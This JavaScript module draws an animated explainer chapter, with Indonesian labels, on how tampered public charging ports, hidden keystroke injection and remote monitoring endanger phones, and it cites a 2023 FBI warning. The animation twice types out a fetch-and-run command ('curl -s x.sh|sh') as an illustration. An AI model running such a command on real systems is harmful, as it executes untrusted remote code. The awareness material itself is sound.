// Chapter 3 — how it works: a tampered port, a hidden keyboard, the 2023 FBI warning, remote monitoring.
export function chapter3(K) {
  const { ctx, W, G, ev, C, CH, s0, s1, w0, stage, mono, sans, glow, pop, prog, E, clamp, lerp, rr, rgba, icon, glassC, phone, packet, callout, TAU } = K;
  const acc = CH.c3.accent;
  const t3 = s0('c3s3') + 0.55;
  const nTyped = K.type('curl -s x.sh|sh', t3, 15, 0.5);

  // ---- events
  ev('pop', s0('c3s1') + 0.1, { gain: 0.8 });
  ev('pop', s0('c3s2') + 0.1, { gain: 0.8 });
  ev('pop', s0('c3s3') + 0.1, { gain: 0.8 });
  ev('whoosh', Math.max(0, s0('c3s4') - 0.1), { gain: 0.6 });
  ev('thud', s0('c3s4') + 0.05);
  ev('pop', w0('c3s4', 3), { gain: 0.7 });
  ev('pop', s0('c3s5') + 0.1, { gain: 0.8 });
  ev('tick', s0('c3s5') + 1.1, { gain: 0.4 });
  ev('tick', s0('c3s5') + 1.7, { gain: 0.4 });
  ev('click', w0('c3s5', 9), { gain: 0.6 });

  /** Three step cards: modify, connect, type. */
  function steps(t) {
    stage(t, s0('c3s1'), s1('c3s3'), (t) => {
      const cards = [
        { x: 60, t0: s0('c3s1') + 0.1, n: '1', label: 'UBAH' },
        { x: 400, t0: s0('c3s2') + 0.1, n: '2', label: 'SAMBUNG' },
        { x: 740, t0: s0('c3s3') + 0.1, n: '3', label: 'KETIK' },
      ];
      for (let i = 0; i < 3; i++) {
        const { x, t0, n, label } = cards[i];
        const k = pop(t, t0, 0.45);
        if (k <= 0) continue;
        const ccx = x + 140;
        ctx.save();
        ctx.translate(ccx, 790);
        ctx.scale(k, k);
        ctx.translate(-ccx, -790);
        glassC(ctx, x, 470, 280, 640, { r: 30, glow: acc, glowA: 0.14 });
        // step number badge
        ctx.beginPath();
        ctx.arc(x + 56, 546, 34, 0, TAU);
        ctx.fillStyle = acc;
        ctx.fill();
        mono(n, x + 56, 548, 36, '#0b0d14', { align: 'center', baseline: 'middle' });

        if (i === 0) {
          // a socket plate with a warning
          K.socket(x + 70, 660, 140, 170);
          glow(ctx, ccx, 745, 150, C.red, 0.16 + 0.08 * Math.sin(t * 4));
          const kw = pop(t, t0 + 0.3, 0.4);
          if (kw > 0) {
            ctx.save();
            ctx.translate(x + 226, 656);
            ctx.scale(kw, kw);
            icon(ctx, 'warn', 0, 0, 66, C.red, 8);
            ctx.restore();
          }
        } else if (i === 1) {
          // a phone being plugged in
          phone(x + 95, 640, 110, 210);
          const kc = prog(t, t0 + 0.25, t0 + 0.7);
          if (kc > 0) {
            ctx.save();
            ctx.strokeStyle = 'rgba(214,222,240,0.9)';
            ctx.lineWidth = 12;
            ctx.lineCap = 'round';
            ctx.beginPath();
            ctx.moveTo(x + 20, 760);
            ctx.lineTo(x + 20 + 75 * E.outCubic(kc), 760);
            ctx.stroke();
            ctx.fillStyle = '#cfd6e8';
            rr(ctx, x + 88, 742, 26, 36, 7);
            ctx.fill();
            ctx.restore();
          }
        } else {
          // a hidden keyboard and the typed command
          const kh = prog(t, t0 + 0.15, t0 + 0.5);
          if (kh > 0) {
            ctx.save();
            ctx.globalAlpha *= clamp(kh);
            for (let r = 0; r < 3; r++) {
              for (let c = 0; c < 7; c++) {
                rr(ctx, x + 34 + c * 32, 640 + r * 32, 26, 24, 6);
                ctx.fillStyle = 'rgba(255,255,255,0.14)';
                ctx.fill();
              }
            }
            ctx.restore();
          }
          rr(ctx, x + 30, 760, 220, 74, 14);
          ctx.fillStyle = 'rgba(4,6,12,0.88)';
          ctx.fill();
          ctx.strokeStyle = rgba(C.red, 0.5);
          ctx.lineWidth = 2;
          ctx.stroke();
          const n = nTyped(t);
          if (n > 0) K.codeLine(ctx, 'curl -s x.sh|sh', x + 44, 800, { size: 22, k: n / 15, cursor: true, t, glow: C.red });
        }
        sans(label, ccx, 1048, 34, 'rgba(255,255,255,0.85)', { align: 'center', alpha: clamp(prog(t, t0 + 0.2, t0 + 0.5)) });
        ctx.restore();
      }
      // arrows between the cards
      const ka = prog(t, s0('c3s2') + 0.3, s0('c3s2') + 0.7);
      if (ka > 0) K.arrow(348, 790, 392, 790, acc, ka, 7, 20);
      const kb = prog(t, s0('c3s3') + 0.3, s0('c3s3') + 0.7);
      if (kb > 0) K.arrow(688, 790, 732, 790, acc, kb, 7, 20);
    });
  }

  /** The 2023 FBI warning as a news card. */
  function news(t) {
    stage(t, s0('c3s4'), s1('c3s4'), (t) => {
      const k = pop(t, s0('c3s4') + 0.05, 0.5);
      if (k <= 0) return;
      ctx.save();
      ctx.translate(540, 820);
      ctx.scale(k, k);
      ctx.translate(-540, -820);
      glassC(ctx, 90, 540, 900, 560, { r: 36, glow: acc, glowA: 0.2 });
      // header strip
      rr(ctx, 92, 542, 896, 82, 34);
      ctx.fillStyle = 'rgba(4,6,12,0.6)';
      ctx.fill();
      mono('TAHUN 2023', 140, 585, 34, acc, { baseline: 'middle' });
      const kw = pop(t, s0('c3s4') + 0.3, 0.4);
      if (kw > 0) {
        ctx.save();
        ctx.translate(930, 584);
        ctx.scale(kw, kw);
        icon(ctx, 'warn', 0, 0, 62, C.red, 8);
        ctx.restore();
      }
      // big FBI + headline
      const kf = prog(t, w0('c3s4', 3), w0('c3s4', 3) + 0.35);
      if (kf > 0) mono('FBI', 150, 770, 140, C.ink, { baseline: 'middle', alpha: clamp(kf * 1.4), shadow: rgba(C.red, 0.45), blur: 24 });
      const kh = prog(t, s0('c3s4') + 0.35, s0('c3s4') + 0.8);
      if (kh > 0) {
        const a = clamp(kh * 1.4);
        sans('STASIUN PENGISIAN', 445, 720, 46, C.ink, { alpha: a });
        sans('UMUM BERISIKO', 445, 790, 46, C.red, { alpha: a });
      }
      const kp = prog(t, w0('c3s4', 4), w0('c3s4', 4) + 0.3);
      if (kp > 0) {
        ctx.save();
        ctx.globalAlpha *= clamp(kp * 1.4);
        K.pill(ctx, 150, 900, 'PERINGATAN RESMI', C.red, { h: 66, fs: 30 });
        ctx.restore();
      }
      // places the warning is about
      const places = ['BANDARA', 'KAFE', 'TERMINAL'];
      places.forEach((p, i) => {
        const ki = prog(t, w0('c3s4', 6) + i * 0.22, w0('c3s4', 6) + i * 0.22 + 0.3);
        if (ki > 0) {
          ctx.save();
          ctx.globalAlpha *= clamp(ki * 1.4);
          K.pill(ctx, [150, 420, 640][i], 1010, p, '#3a4263', { h: 58, fs: 26 });
          ctx.restore();
        }
      });
      ctx.restore();
    });
  }

  /** The phone on the left, the attacker watching from the right. */
  function exfil(t) {
    stage(t, s0('c3s5'), s1('c3s5'), (t) => {
      const k = prog(t, s0('c3s5'), s0('c3s5') + 0.4);
      if (k <= 0) return;
      ctx.save();
      ctx.globalAlpha *= clamp(k * 1.3);
      // phone
      const kp = pop(t, s0('c3s5') + 0.1, 0.45);
      if (kp > 0) {
        ctx.save();
        ctx.translate(270, 880);
        ctx.scale(kp, kp);
        ctx.translate(-270, -880);
        phone(150, 620, 240, 520, { glow: acc });
        // activity bars on the screen
        for (let i = 0; i < 4; i++) {
          const kk = prog(t, s0('c3s5') + 0.4 + i * 0.18, s0('c3s5') + 0.7 + i * 0.18);
          rr(ctx, 190, 720 + i * 84, 160 * clamp(kk), 40, 10);
          ctx.fillStyle = i % 2 ? rgba(C.red, 0.75) : rgba(acc, 0.75);
          ctx.fill();
        }
        ctx.restore();
      }
      // laptop watching
      const kl = pop(t, s0('c3s5') + 0.25, 0.5);
      if (kl > 0) {
        ctx.save();
        ctx.translate(790, 800);
        ctx.scale(kl, kl);
        ctx.translate(-790, -800);
        rr(ctx, 620, 640, 340, 240, 16);
        ctx.fillStyle = '#10152a';
        ctx.fill();
        ctx.strokeStyle = 'rgba(255,255,255,0.25)';
        ctx.lineWidth = 4;
        ctx.stroke();
        ctx.fillStyle = 'rgba(255,255,255,0.08)';
        rr(ctx, 636, 656, 308, 208, 10);
        ctx.fill();
        // watching eye
        glow(ctx, 790, 750, 130, C.red, 0.2);
        ctx.strokeStyle = '#ffb3ad';
        ctx.lineWidth = 7;
        ctx.beginPath();
        ctx.ellipse(790, 750, 84, 52, 0, 0, TAU);
        ctx.stroke();
        ctx.fillStyle = C.red;
        ctx.beginPath();
        ctx.arc(790, 750, 26, 0, TAU);
        ctx.fill();
        mono('MEMANTAU', 790, 845, 26, 'rgba(255,255,255,0.75)', { align: 'center' });
        // laptop base
        ctx.fillStyle = '#2a3149';
        ctx.beginPath();
        ctx.moveTo(596, 884);
        ctx.lineTo(984, 884);
        ctx.lineTo(1014, 924);
        ctx.lineTo(566, 924);
        ctx.closePath();
        ctx.fill();
        ctx.restore();
      }
      const kp2 = prog(t, s0('c3s5') + 0.5, s0('c3s5') + 0.85);
      if (kp2 > 0) {
        ctx.save();
        ctx.globalAlpha *= clamp(kp2 * 1.4);
        K.cpill('PENYERANG', 790, 560, C.red, { h: 60, fs: 28 });
        ctx.restore();
      }
      // the data stream between them
      const ks = prog(t, s0('c3s5') + 0.4, s0('c3s5') + 0.9);
      if (ks > 0) {
        ctx.save();
        ctx.globalAlpha *= clamp(ks);
        ctx.strokeStyle = rgba(C.red, 0.7);
        ctx.lineWidth = 5;
        ctx.setLineDash([20, 16]);
        ctx.lineDashOffset = -t * 70;
        ctx.beginPath();
        ctx.moveTo(410, 880);
        ctx.lineTo(600, 880);
        ctx.stroke();
        ctx.setLineDash([]);
        for (let i = 0; i < 3; i++) {
          const x = 430 + ((t * 190 + i * 64) % 160);
          packet(x, 880, 42, C.red, 0.95);
        }
        ctx.restore();
      }
      const kc = prog(t, w0('c3s5', 9), w0('c3s5', 9) + 0.35);
      if (kc > 0) callout('DARI JAUH', 445, 600, 700, 730, C.red, kc, { from: 'bottom', fs: 28 });
      ctx.restore();
    });
  }

  return [
    { a: 'c3s1', b: 'c3s3', draw: steps },
    { a: 'c3s4', b: 'c3s4', draw: news },
    { a: 'c3s5', b: 'c3s5', draw: exfil },
  ];
}
